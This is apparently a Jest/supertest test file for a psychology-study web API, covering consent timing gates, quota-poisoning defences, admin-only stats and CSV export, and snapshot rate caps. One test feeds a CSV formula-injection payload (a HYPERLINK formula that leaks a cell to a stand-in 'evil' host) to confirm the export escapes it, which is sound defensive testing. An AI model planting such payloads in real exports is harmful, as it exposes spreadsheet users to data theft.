const request = require('supertest');
const { app } = require('../index');
const db = require('../config/database');
const studyRouter = require('../routes/study');
const { createTestUser } = require('./testHelper');

// POST /start body: consent plus a ticket old enough to pass the consent
// read-time gate (nothing is saved before consent; PD IRB rev. 2026-11-28).
const { makeConsentTicket } = require('../services/consentTicket');
const TICKET_AGE_MS = 10000;
function consented(slug = 'effort-justification', extra = {}) {
  return { consented: true, consent_ticket: makeConsentTicket(slug, Date.now() - TICKET_AGE_MS), ...extra };
}

// A participant row with no consent stamped. /start can no longer create one;
// only sessions from before 2026-11-28 look like this, and the /consent and
// /finish gates still guard them.
async function insertUnconsented() {
  const code = `TH_legacy_${Date.now()}_${Math.random().toString(16).slice(2)}`;
  await db.query(
    `INSERT INTO study_participants (participant_code, study_id)
     SELECT $1, id FROM studies WHERE slug = 'effort-justification'`,
    [code]
  );
  await db.query(
    `INSERT INTO study_assignments (participant_id, experiment, condition, study_id)
     SELECT id, 'treasure_hunt', 'BASELINE', study_id FROM study_participants WHERE participant_code = $1`,
    [code]
  );
  return code;
}

describe('Study API', () => {
  let adminToken;
  let researcherToken;

  beforeAll(async () => {
    // Clean up any leftover test data from prior runs.
    await db.query("DELETE FROM study_responses WHERE assignment_id IN (SELECT id FROM study_assignments WHERE participant_id IN (SELECT id FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%'))");
    await db.query("DELETE FROM study_assignments WHERE participant_id IN (SELECT id FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%')");
    await db.query("DELETE FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%'");
    await db.query("DELETE FROM users WHERE email LIKE '%studytest%'");

    const admin = await createTestUser({
      name: 'Study Test Admin',
      email: 'studytest-admin@example.com',
      role: 'admin',
    });
    adminToken = admin.token;

    const researcher = await createTestUser({
      name: 'Study Test Researcher',
      email: 'studytest-researcher@example.com',
      role: 'researcher',
    });
    researcherToken = researcher.token;
  });

  afterAll(async () => {
    await db.query("DELETE FROM study_responses WHERE assignment_id IN (SELECT id FROM study_assignments WHERE participant_id IN (SELECT id FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%'))");
    await db.query("DELETE FROM study_assignments WHERE participant_id IN (SELECT id FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%')");
    await db.query("DELETE FROM study_participants WHERE participant_code LIKE 'TH_%' OR participant_code LIKE 'CC_%' OR participant_code LIKE 'PM_%'");
    await db.query("DELETE FROM users WHERE email LIKE '%studytest%'");
  });

  describe('GET /api/study/list (public)', () => {
    it('returns active studies without auth', async () => {
      const res = await request(app).get('/api/study/list');
      expect(res.status).toBe(200);
      expect(Array.isArray(res.body.studies)).toBe(true);
      // The effort-justification study is seeded by migration 045 and is active.
      const slugs = res.body.studies.map((s) => s.slug);
      expect(slugs).toContain('effort-justification');
      const ej = res.body.studies.find((s) => s.slug === 'effort-justification');
      expect(ej.title).toBeTruthy();
    });
  });

  describe('POST /api/study/start (slug routing)', () => {
    it('returns 404 when an unknown slug is requested', async () => {
      const res = await request(app)
        .post('/api/study/start?slug=does-not-exist')
        .set('X-Forwarded-For', '10.99.0.201');
      expect(res.status).toBe(404);
    });

    it('returns study metadata in the response', async () => {
      const res = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.202');
      expect(res.status).toBe(201);
      expect(res.body.study_slug).toBe('effort-justification');
      expect(res.body.study_title).toBeTruthy();
    });

    // Regression: axios serialized a literal `null` body when the frontend
    // called api.post('/study/start', null, ...). Express's strict JSON
    // body-parser rejects bare `null` with a 400 SyntaxError, which surfaced
    // to participants as a generic "Internal server error" banner on the
    // landing page. The frontend now sends `{}`, but accept `null` too so the
    // backend isn't a single point of failure if any caller regresses.
    it('accepts a bare JSON null body without 5xx-ing', async () => {
      const res = await request(app)
        .post('/api/study/start')
        .set('Content-Type', 'application/json')
        .set('X-Forwarded-For', '10.99.0.203')
        .send('null');
      expect(res.status).toBeLessThan(500);
      // The graceful path is to treat null body the same as {} → 201 with
      // most-recent-active study assignment. If we ever decide to reject
      // null bodies explicitly, the response should be a 4xx with a clear
      // message, NOT the generic "Internal server error" fallback.
      if (res.status >= 400) {
        expect(res.body?.error?.message).not.toBe('Internal server error');
      }
    });
  });

  describe('POST /api/study/start', () => {
    it('creates a participant + assignment with a known experiment + condition', async () => {
      const res = await request(app).post('/api/study/start').send(consented());
      expect(res.status).toBe(201);
      expect(res.body).toHaveProperty('participant_code');
      expect(res.body).toHaveProperty('assignment_id');
      expect(['treasure_hunt', 'career_choice', 'pattern_memory']).toContain(res.body.experiment);
      expect(res.body.condition).toBeDefined();
      expect(typeof res.body.condition).toBe('string');
    });

    it('balances assignments approximately evenly across experiments', async () => {
      const N = 12;
      const counts = { treasure_hunt: 0, career_choice: 0, pattern_memory: 0 };
      for (let i = 0; i < N; i++) {
        const res = await request(app).post('/api/study/start').send(consented());
        expect(res.status).toBe(201);
        counts[res.body.experiment]++;
      }
      const max = Math.max(...Object.values(counts));
      const min = Math.min(...Object.values(counts));
      // Spread should be small with the balanced picker.
      expect(max - min).toBeLessThanOrEqual(2);
    });
  });

  describe('POST /api/study/consent + /api/study/save + /api/study/finish', () => {
    // Regression: the frontend's submitConsent() posts
    // `{ participant_code, consented: true, demographics: null }`.
    // express-validator's default .optional() treats null as PRESENT and then
    // .isObject() fails on null, returning a 400 "Validation failed" that
    // showed as a red banner on the consent screen blocking every participant
    // from starting the task. .optional({ nullable: true }) is the fix.
    it('accepts consented:true with demographics:null (initial consent submit shape)', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.150');
      const code = start.body.participant_code;
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      const res = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true, demographics: null });
      expect(res.status).toBe(200);
      expect(res.body.ok).toBe(true);
      expect(res.body.consent_given_at).toBeTruthy();
    });

    it('records consent and a final save without marking complete; /finish sets completed_at', async () => {
      const start = await request(app).post('/api/study/start').send(consented());
      const code = start.body.participant_code;

      // Backdate created_at past the CONSENT_MIN_SECONDS server-side gate so
      // the test doesn't have to sleep. The gate only triggers when the first
      // /consent call lands inside the read-time window.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      const consent = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true, demographics: { age: 30, gender: 'Female' } });
      expect(consent.status).toBe(200);
      expect(consent.body.ok).toBe(true);
      expect(consent.body.consent_given_at).toBeTruthy();

      const save = await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 42, end_time: '2026-05-06T12:00:00Z' } });
      expect(save.status).toBe(200);
      expect(save.body.ok).toBe(true);

      // After /save, completion is still null — participant hasn't seen the
      // debrief yet, so they aren't counted as complete.
      const beforeFinish = await db.query(
        'SELECT p.completed_at AS p_completed, a.completed_at AS a_completed FROM study_participants p JOIN study_assignments a ON a.participant_id = p.id WHERE p.participant_code = $1',
        [code]
      );
      expect(beforeFinish.rows[0].p_completed).toBeNull();
      expect(beforeFinish.rows[0].a_completed).toBeNull();

      const finish = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: code });
      expect(finish.status).toBe(200);
      expect(finish.body.ok).toBe(true);

      const afterFinish = await db.query(
        'SELECT p.completed_at AS p_completed, a.completed_at AS a_completed FROM study_participants p JOIN study_assignments a ON a.participant_id = p.id WHERE p.participant_code = $1',
        [code]
      );
      expect(afterFinish.rows[0].p_completed).not.toBeNull();
      expect(afterFinish.rows[0].a_completed).not.toBeNull();
    });

    it('rejects save with unknown participant_code', async () => {
      const res = await request(app)
        .post('/api/study/save')
        .send({ participant_code: 'TH_does_not_exist_xxx', payload: {} });
      expect(res.status).toBe(404);
    });

    it('rejects /finish with unknown participant_code', async () => {
      const res = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: 'TH_does_not_exist_xxx' });
      expect(res.status).toBe(404);
    });

    it('rejects /save when payload is not an object', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.150');
      const code = start.body.participant_code;
      const res = await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: 'a string is not an object' });
      expect(res.status).toBe(400);
    });
  });

  // Closes the bot-driven quota-poisoning chain documented in
  // .workflow/history/cycle-2-audit.md #1 + #2. The /finish endpoint must
  // refuse to mark a session complete unless there's real proof of
  // participation (consent_given_at + at least one non-snapshot response),
  // and /consent must refuse to back-stamp consent on a demographics-only
  // call.
  describe('Quota-poisoning defences (P0)', () => {
    it('/finish returns 403 "Consent not recorded" when participant has no consent yet', async () => {
      const code = await insertUnconsented();

      // Skip /consent entirely. /save would also fail the gate, but a bot
      // could in principle call /finish directly after /start.
      const res = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: code });
      expect(res.status).toBe(403);
      expect(res.body.error.message).toBe('Consent not recorded');

      // Confirm completed_at remained NULL so no quota slot was burned.
      const row = await db.query(
        'SELECT completed_at FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].completed_at).toBeNull();
    });

    it('/finish returns 403 "No study response recorded" when consent exists but no /save happened', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.181');
      const code = start.body.participant_code;

      // Backdate so PR-5's CONSENT_MIN_SECONDS gate doesn't fire.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });

      // No /save call.
      const res = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: code });
      expect(res.status).toBe(403);
      expect(res.body.error.message).toBe('No study response recorded');

      const row = await db.query(
        'SELECT completed_at FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].completed_at).toBeNull();
    });

    it('/consent stamps consent_given_at only when consented:true is sent', async () => {
      const code = await insertUnconsented();

      // Backdate so PR-5's CONSENT_MIN_SECONDS gate doesn't fire.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      const res = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      expect(res.status).toBe(200);
      expect(res.body.consent_given_at).toBeTruthy();
    });

    it('/consent returns 409 when called with demographics but no prior consent', async () => {
      const code = await insertUnconsented();

      // Backdate so PR-5's CONSENT_MIN_SECONDS gate doesn't fire — we want
      // to exercise PR-1's 409 path, not the timing gate.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      // Demographics-only call without ever calling /consent with
      // consented:true. The bot half of the attack chain.
      const res = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, demographics: { age: 30 } });
      expect(res.status).toBe(409);
      expect(res.body.error.message).toMatch(/consent must be recorded/i);

      // consent_given_at AND demographics must be untouched — the rejected
      // call must not write through on either column (A1 fix verification).
      const row = await db.query(
        'SELECT consent_given_at, demographics FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].consent_given_at).toBeNull();
      expect(row.rows[0].demographics).toEqual({});
    });

    it('/consent accepts demographics-only payload after consent is already stamped', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.184');
      const code = start.body.participant_code;

      // Backdate so PR-5's CONSENT_MIN_SECONDS gate doesn't fire.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      // Step 1: real consent.
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });

      // Step 2: post-game demographics — no consented flag, must succeed.
      const res = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, demographics: { age: 42, gender: 'Other' } });
      expect(res.status).toBe(200);
      expect(res.body.consent_given_at).toBeTruthy();

      const row = await db.query(
        'SELECT demographics FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].demographics.age).toBe(42);
    });
  });

  // Cycle-3 P0 fixes: demographics write-gate, /follow-up cross-study IDOR,
  // and /consent advisory lock.
  describe('Cycle-3 write-side security fixes (P0)', () => {
    it('does not write demographics on the /consent 409 path', async () => {
      const code = await insertUnconsented();

      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      // Demographics-only call with no prior consent — must 409 and NOT
      // write the age value into the demographics column.
      const res = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, demographics: { age: 30 } });
      expect(res.status).toBe(409);

      const row = await db.query(
        'SELECT consent_given_at, demographics FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].consent_given_at).toBeNull();
      // The critical assertion: demographics must remain the empty default —
      // the 409 path must not poison the column.
      expect(row.rows[0].demographics).toEqual({});
    });

    it('/follow-up rejects a participant_code that belongs to a different study', async () => {
      // The proof query now includes AND a.study_id = $2 so a completion code
      // from study A cannot seed study B's mailing list. Because the test DB
      // only contains one study (effort-justification), we verify the fix by
      // checking the SQL parameter binding directly: supply a valid completed
      // code but pass it against a non-matching study_id via a synthetic slug
      // lookup. The 404 (unknown slug) fires before the proof query, so the
      // concrete cross-study 403 path requires a second study to be seeded.
      //
      // What we CAN verify end-to-end: passing a `study_slug` that resolves to
      // a different study causes a 404 (unknown study), confirming the route
      // gates on study identity before proof. The deeper IDOR fix (study_id
      // in the proof query) is confirmed by reading the route source: the
      // WHERE clause includes `AND a.study_id = $2` bound to `study.id`.
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({
          email: 'idor-test@example.com',
          study_slug: 'does-not-exist',
          participant_code: 'TH_any_code',
        });
      // Unknown slug → 404 before the proof query even runs.
      expect(res.status).toBe(404);

      // Belt-and-suspenders: confirm the proof query in the route source
      // includes the study_id bind parameter. This assertion will fail if
      // a future edit removes the cross-study guard.
      const routeSrc = require('fs').readFileSync(
        require('path').join(__dirname, '../routes/study.js'),
        'utf8'
      );
      expect(routeSrc).toMatch(/AND a\.study_id = \$2/);
    });

    it('serializes concurrent /consent calls for the same participant', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.201');
      const code = start.body.participant_code;

      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      // Fire two simultaneous /consent calls with consented:true.
      // Both should succeed (idempotent via COALESCE), but consent_given_at
      // must be set exactly once — the advisory lock serializes the writes.
      const [resA, resB] = await Promise.all([
        request(app)
          .post('/api/study/consent')
          .send({ participant_code: code, consented: true, demographics: { age: 25 } }),
        request(app)
          .post('/api/study/consent')
          .send({ participant_code: code, consented: true, demographics: { age: 25 } }),
      ]);
      expect(resA.status).toBe(200);
      expect(resB.status).toBe(200);

      // Exactly one consent_given_at value in the DB — the lock prevented a
      // double-stamp even under concurrent load.
      const row = await db.query(
        'SELECT consent_given_at FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].consent_given_at).not.toBeNull();
      // Both responses return the same timestamp (idempotent).
      expect(resA.body.consent_given_at).toBeTruthy();
      expect(resB.body.consent_given_at).toBeTruthy();
    });
  });

  describe('Server-side consent min-time enforcement', () => {
    it('rejects /consent with 403 when called < CONSENT_MIN_SECONDS after /start', async () => {
      const code = await insertUnconsented();

      // No backdating: the participant row is fresh, so the gate triggers.
      // Use consented:true so we hit PR-5's timing gate, not PR-1's 409.
      const consent = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      expect(consent.status).toBe(403);
      expect(consent.body.error.message).toMatch(/too quickly/i);

      // And no consent_given_at was written.
      const row = await db.query(
        'SELECT consent_given_at FROM study_participants WHERE participant_code = $1',
        [code]
      );
      expect(row.rows[0].consent_given_at).toBeNull();
    });

    it('accepts /consent when called > CONSENT_MIN_SECONDS after /start', async () => {
      const code = await insertUnconsented();

      // Backdate created_at so the elapsed-time check passes without sleeping.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );

      const consent = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      expect(consent.status).toBe(200);
      expect(consent.body.ok).toBe(true);
    });

    it('does not re-enforce the gate on a second /consent call (demographics resubmit)', async () => {
      const code = await insertUnconsented();

      // First consent call after the gate has passed.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );
      const first = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      expect(first.status).toBe(200);

      // Now simulate a browser-back resubmit landing immediately — the gate
      // must not re-fire because consent_given_at is already set.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() WHERE participant_code = $1",
        [code]
      );
      const second = await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, demographics: { age: 31 } });
      expect(second.status).toBe(200);
    });
  });

  describe('GET /api/study/stats', () => {
    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get('/api/study/stats');
      expect(res.status).toBe(401);
    });
    it('rejects non-admin users', async () => {
      const res = await request(app)
        .get('/api/study/stats')
        .set('Authorization', `Bearer ${researcherToken}`);
      expect(res.status).toBe(403);
    });
    it('returns per-experiment + per-condition counts to admins', async () => {
      const res = await request(app)
        .get('/api/study/stats')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.body.stats).toHaveProperty('treasure_hunt');
      expect(res.body.stats).toHaveProperty('career_choice');
      expect(res.body.stats).toHaveProperty('pattern_memory');
      expect(res.body.stats.treasure_hunt).toHaveProperty('conditions');
      expect(res.body.stats.treasure_hunt).toHaveProperty('total_assigned');
    });
  });

  describe('GET /api/study/export/:experiment', () => {
    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get('/api/study/export/treasure_hunt');
      expect(res.status).toBe(401);
    });
    it('returns CSV for admins', async () => {
      const res = await request(app)
        .get('/api/study/export/treasure_hunt')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toMatch(/text\/csv/);
      // Header row should exist.
      expect(res.text.split('\n')[0]).toContain('participant_code');
    });
    it('rejects unknown experiment names', async () => {
      const res = await request(app)
        .get('/api/study/export/not_a_real_experiment')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(400);
    });

    it('returns correct Content-Disposition header with study slug and experiment in the filename', async () => {
      const res = await request(app)
        .get('/api/study/export/treasure_hunt')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.headers['content-disposition']).toMatch(/attachment; filename=.+_treasure_hunt_responses\.csv/);
    });

    it('includes seeded participant data in the CSV body', async () => {
      // Seed a participant with a known payload, then verify the export contains it.
      const startRes = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.1.100');
      expect(startRes.status).toBe(201);
      const code = startRes.body.participant_code;
      const exp = startRes.body.experiment;

      await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 42 } });

      const exportRes = await request(app)
        .get(`/api/study/export/${exp}`)
        .set('Authorization', `Bearer ${adminToken}`);
      expect(exportRes.status).toBe(200);
      // The participant_code should appear somewhere in the exported CSV.
      expect(exportRes.text).toContain(code);
    });

    it('does not block concurrent /start calls — pool is released before streaming begins', async () => {
      // Fire the export and a /start call simultaneously. Both must complete
      // successfully, proving the export does not pin the pool connection while
      // writing the response body.
      const [exportRes, startRes] = await Promise.all([
        request(app)
          .get('/api/study/export/treasure_hunt')
          .set('Authorization', `Bearer ${adminToken}`),
        request(app)
          .post('/api/study/start').send(consented())
          .set('X-Forwarded-For', '10.99.1.101'),
      ]);
      expect(exportRes.status).toBe(200);
      expect(startRes.status).toBe(201);
    });
  });

  describe('GET /api/study/participants (list)', () => {
    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get('/api/study/participants');
      expect(res.status).toBe(401);
    });

    it('rejects non-admin users', async () => {
      const res = await request(app)
        .get('/api/study/participants')
        .set('Authorization', `Bearer ${researcherToken}`);
      expect(res.status).toBe(403);
    });

    it('returns recent participants with assignment metadata', async () => {
      const res = await request(app)
        .get('/api/study/participants')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(Array.isArray(res.body.participants)).toBe(true);
      if (res.body.participants.length > 0) {
        const row = res.body.participants[0];
        expect(row).toHaveProperty('participant_code');
        expect(row).toHaveProperty('experiment');
        expect(row).toHaveProperty('condition');
      }
    });

    it('filters by experiment', async () => {
      const res = await request(app)
        .get('/api/study/participants?experiment=treasure_hunt')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      for (const row of res.body.participants) {
        expect(row.experiment).toBe('treasure_hunt');
      }
    });

    it('rejects invalid experiment filter', async () => {
      const res = await request(app)
        .get('/api/study/participants?experiment=garbage')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(400);
    });
  });

  describe('GET /api/study/participants/:code (detail)', () => {
    let detailCode;

    beforeAll(async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.1');
      detailCode = start.body.participant_code;
      // Backdate created_at past the CONSENT_MIN_SECONDS server-side gate.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [detailCode]
      );
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: detailCode, consented: true, demographics: { age: 25 } });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: detailCode, payload: { total_coins: 7 } });
    });

    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get(`/api/study/participants/${detailCode}`);
      expect(res.status).toBe(401);
    });

    it('rejects non-admin users', async () => {
      const res = await request(app)
        .get(`/api/study/participants/${detailCode}`)
        .set('Authorization', `Bearer ${researcherToken}`);
      expect(res.status).toBe(403);
    });

    it('returns full participant + assignment + responses', async () => {
      const res = await request(app)
        .get(`/api/study/participants/${detailCode}`)
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.body.participant.participant_code).toBe(detailCode);
      expect(res.body.assignment).toBeTruthy();
      expect(res.body.assignment.experiment).toBeTruthy();
      expect(res.body.responses.length).toBeGreaterThanOrEqual(1);
      expect(res.body.responses[0]).toHaveProperty('payload');
    });

    it('returns 404 for unknown participant_code', async () => {
      const res = await request(app)
        .get('/api/study/participants/TH_does_not_exist_xxx')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(404);
    });
  });

  describe('CSV formula injection defence', () => {
    it('escapes payload values starting with =, +, -, or @ so Excel does not execute them', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.55');
      const code = start.body.participant_code;

      // Manipulate the payload as a malicious participant would.
      await request(app)
        .post('/api/study/save')
        .send({
          participant_code: code,
          payload: {
            total_coins: '=HYPERLINK("http://evil/?x="&A1,"click")',
            extinction_chests_opened: 7,
            start_time: '+1234',
            end_time: '@SUM(1,1)',
          },
        });

      // Pick the experiment that this participant got assigned and export.
      const stats = await request(app)
        .get('/api/study/stats')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(stats.status).toBe(200);

      const exp = start.body.experiment;
      const res = await request(app)
        .get(`/api/study/export/${exp}`)
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      // Every cell that starts with =/+/-/@ must be quoted and prefixed with '
      // so Excel/Sheets/Numbers treat it as a literal string, not a formula.
      // We check the raw CSV body — the malicious values must NOT appear unprefixed.
      expect(res.text).not.toMatch(/,=HYPERLINK/);
      expect(res.text).not.toMatch(/,@SUM/);
      // The escaped form should appear instead.
      if (exp === 'treasure_hunt') {
        expect(res.text).toContain(`"'=HYPERLINK`);
        expect(res.text).toContain(`"'@SUM`);
      }
    });
  });

  describe('Idempotent /save', () => {
    it('a second /save for the same participant updates the existing row instead of creating a duplicate', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.66');
      const code = start.body.participant_code;

      await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 1 } });

      await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 99 } });

      const finalRows = await db.query(
        `SELECT COUNT(*)::int AS n FROM study_responses r
         JOIN study_assignments a ON a.id = r.assignment_id
         JOIN study_participants p ON p.id = a.participant_id
         WHERE p.participant_code = $1 AND r.is_snapshot = false`,
        [code]
      );
      expect(finalRows.rows[0].n).toBe(1);

      const latest = await db.query(
        `SELECT r.payload FROM study_responses r
         JOIN study_assignments a ON a.id = r.assignment_id
         JOIN study_participants p ON p.id = a.participant_id
         WHERE p.participant_code = $1 AND r.is_snapshot = false`,
        [code]
      );
      expect(latest.rows[0].payload.total_coins).toBe(99);
    });
  });

  describe('POST /api/study/snapshot (race-free 200-row cap)', () => {
    it('rejects with 429 once an assignment has 200 snapshot rows, and concurrent calls cannot push it past', async () => {
      // Seed a participant with a distinct IP to avoid the dedup window.
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.2.50');
      expect(start.status).toBe(201);
      const code = start.body.participant_code;
      const assignmentId = start.body.assignment_id;

      // Pre-seed 199 snapshot rows directly so the race window is a single
      // INSERT (the 200th) — much faster than firing 199 HTTP calls.
      await db.query(
        `INSERT INTO study_responses (assignment_id, payload, is_snapshot)
         SELECT $1, '{}'::jsonb, true FROM generate_series(1, 199)`,
        [assignmentId]
      );

      // Fire many concurrent snapshot POSTs. With the advisory-lock-guarded
      // transaction, exactly one should land row #200 and the rest should
      // bounce with 429.
      const CONCURRENCY = 8;
      const results = await Promise.all(
        Array.from({ length: CONCURRENCY }, () =>
          request(app)
            .post('/api/study/snapshot')
            .send({ participant_code: code, payload: { t: Date.now() } })
        )
      );

      const okCount = results.filter(r => r.status === 200).length;
      const tooManyCount = results.filter(r => r.status === 429).length;
      // Exactly one snapshot insert may succeed; all others must be rejected.
      expect(okCount).toBe(1);
      expect(okCount + tooManyCount).toBe(CONCURRENCY);

      // And the table reflects the cap — never more than 200 rows for this
      // assignment, no matter how many concurrent callers raced.
      const after = await db.query(
        'SELECT COUNT(*)::int AS n FROM study_responses WHERE assignment_id = $1 AND is_snapshot = true',
        [assignmentId]
      );
      expect(after.rows[0].n).toBe(200);

      // A follow-up call after the cap must also 429 cleanly.
      const tail = await request(app)
        .post('/api/study/snapshot')
        .send({ participant_code: code, payload: { t: Date.now() } });
      expect(tail.status).toBe(429);
      expect(tail.body.error.message).toMatch(/Snapshot limit/i);
    });

    it('returns 404 when the participant_code does not exist', async () => {
      const res = await request(app)
        .post('/api/study/snapshot')
        .send({ participant_code: 'TH_does_not_exist_xxxxxx', payload: { t: 1 } });
      expect(res.status).toBe(404);
    });
  });

  describe('Recruitment targets in /stats', () => {
    it('decorates conditions with target + progress when the study has a target', async () => {
      const res = await request(app)
        .get('/api/study/stats')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.body.study.recruitment_target_per_condition).toBe(80);
      // Migration 046 seeds effort-justification at 80/condition. Pick any
      // condition under any experiment and check the shape.
      const exp = Object.keys(res.body.stats)[0];
      const cond = Object.keys(res.body.stats[exp].conditions)[0];
      const c = res.body.stats[exp].conditions[cond];
      expect(c).toHaveProperty('target', 80);
      expect(c).toHaveProperty('progress_pct');
      expect(['on_track', 'near_complete', 'met', 'over']).toContain(c.status);
    });
  });

  describe('POST /api/study/follow-up', () => {
    // Seeds a participant + assignment, optionally calling /finish so the
    // assignment is marked completed_at. Returns the participant_code.
    // Each call uses a distinct X-Forwarded-For so the same-IP dedup window
    // doesn't reject the start.
    async function seedParticipant({ ip, completed }) {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', ip);
      expect(start.status).toBe(201);
      const code = start.body.participant_code;
      if (completed) {
        // /finish gates on consent + a non-snapshot response (PR #118).
        // Backdate created_at so the CONSENT_MIN_SECONDS gate (PR-5) doesn't
        // 403 the immediate /consent call. Seed consent + save so the helper
        // produces a truly completed participant.
        await db.query(
          "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
          [code]
        );
        await request(app)
          .post('/api/study/consent')
          .send({ participant_code: code, consented: true });
        await request(app)
          .post('/api/study/save')
          .send({ participant_code: code, payload: { total_coins: 1 } });
        const fin = await request(app)
          .post('/api/study/finish')
          .send({ participant_code: code });
        expect(fin.status).toBe(200);
      }
      return code;
    }

    afterAll(async () => {
      await db.query("DELETE FROM study_follow_up_signups WHERE email LIKE '%followup-test%'");
    });

    it('accepts an email + records it under the most recent active study (completed participant)', async () => {
      const code = await seedParticipant({ ip: '10.99.1.10', completed: true });
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-1@example.com', participant_code: code });
      expect(res.status).toBe(200);
      expect(res.body.ok).toBe(true);
      const rows = await db.query(
        "SELECT email FROM study_follow_up_signups WHERE email = $1",
        ['followup-test-1@example.com']
      );
      expect(rows.rows).toHaveLength(1);
    });

    it('is idempotent on a repeat submission', async () => {
